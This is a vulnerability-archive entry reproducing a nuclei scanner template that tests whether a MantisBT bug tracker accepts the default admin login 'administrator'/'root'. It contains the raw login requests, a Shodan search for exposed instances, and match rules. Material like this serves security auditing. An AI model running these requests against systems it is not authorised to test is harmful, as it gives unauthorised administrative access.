---
title: 'mantisbt-default-credential: MantisBT Default Admin Login'
cve: ''
severity: 高危
type: ''
vendor: mantisbt
product: MantisBT
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/mantisbt/mantisbt-default-credential.yaml
biupoc_url: https://poc.biu.life/ti/CptFBxS8Xf1MaQ4qO8JHhs6OANtVbnzGNcZQZeMOtIWWoT9m95pdb54mahTpyAqme1PLrWDvdRcI5n9trjsuArqf44BxIN7-
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/mantisbt/mantisbt-default-credential.yaml
- https://mantisbt.org/docs/master/en-US/Admin_Guide/html-single-plain/
- https://mantisbt.org/forums/viewtopic.php?t=25286
- https://mantisbt.org/forums/viewtopic.php?t=21793
- https://stackoverflow.com/questions/30729680/mantis-bug-tracker-what-is-default-admin-password-after-fresh-installation
- https://computingforgeeks.com/install-and-configure-mantis-bug-tracker-on-ubuntu/
- https://7php.com/how-install-a-fresh-mantisbt-opensource-bug-tracker/
- https://mantisbt.org/forums/viewtopic.php?t=18853
- https://www.192-168-1-1-ip.co/router/mantis/mantis/15632/
- https://github.com/projectdiscovery/nuclei-templates/issues/9890
---

# mantisbt-default-credential: MantisBT Default Admin Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/CptFBxS8Xf1MaQ4qO8JHhs6OANtVbnzGNcZQZeMOtIWWoT9m95pdb54mahTpyAqme1PLrWDvdRcI5n9trjsuArqf44BxIN7-) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：MantisBT
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A MantisBT default admin login was discovered.

## PoC

```yaml
id: mantisbt-default-credential

info:
  name: MantisBT Default Admin Login
  author: For3stCo1d,YashVardhanTripathi
  severity: high
  description: A MantisBT default admin login was discovered.
  reference:
    - https://mantisbt.org/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:mantisbt:mantisbt:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    shodan-query: title:"MantisBT"
    product: mantisbt
    vendor: mantisbt
  tags: mantisbt,default-login,vuln

http:
  - raw:
      - |
        GET /login_password_page.php HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /login_password_page.php HTTP/1.1
        Host: {{Hostname}}
        Cookie: MANTIS_secure_session=1; PHPSESSID={{session}}
        Content-Type: application/x-www-form-urlencoded

        return=index.php&username={{username}}
      - |
        POST /login_password_page.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Cookie: MANTIS_secure_session=1; PHPSESSID={{session}}

        return=index.php&username={{username}}&password={{password}}&secure_session=on
      - |
        GET /my_view_page.php HTTP/1.1
        Host: {{Hostname}}

    attack: pitchfork
    payloads:
      username:
        - administrator
      password:
        - root

    matchers-condition: and
    matchers:
      - type: word
        part: body_4
        words:
          - "View Issues"
          - "Change Log"
        condition: and

      - type: regex
        part: header_3
        regex:
          - "Location: .*?/login_cookie_test.php\\?return=account_page.php"

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        name: session
        internal: true
        group: 1
        part: header
        regex:
          - "PHPSESSID=([a-zA-Z0-9]+);"
# digest: 490a0046304402205ec41199664dd311074ac83b22ff6367ebf9de3911c072c82ecd718dc72baeed02205ab9ce1ab4a28f020def4dbda9a0931ab6e39337e20f68c4ccc811ba5a3e340d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_mantisbt-default-credential-mantisbt-default-admin-login.yaml`](../../pocs/2025/2025_mantisbt-default-credential-mantisbt-default-admin-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/mantisbt/mantisbt-default-credential.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/mantisbt/mantisbt-default-credential.yaml
- https://mantisbt.org/docs/master/en-US/Admin_Guide/html-single-plain/
- https://mantisbt.org/forums/viewtopic.php?t=25286
- https://mantisbt.org/forums/viewtopic.php?t=21793
- https://stackoverflow.com/questions/30729680/mantis-bug-tracker-what-is-default-admin-password-after-fresh-installation
- https://computingforgeeks.com/install-and-configure-mantis-bug-tracker-on-ubuntu/
- https://7php.com/how-install-a-fresh-mantisbt-opensource-bug-tracker/
- https://mantisbt.org/forums/viewtopic.php?t=18853
- https://www.192-168-1-1-ip.co/router/mantis/mantis/15632/
- https://github.com/projectdiscovery/nuclei-templates/issues/9890
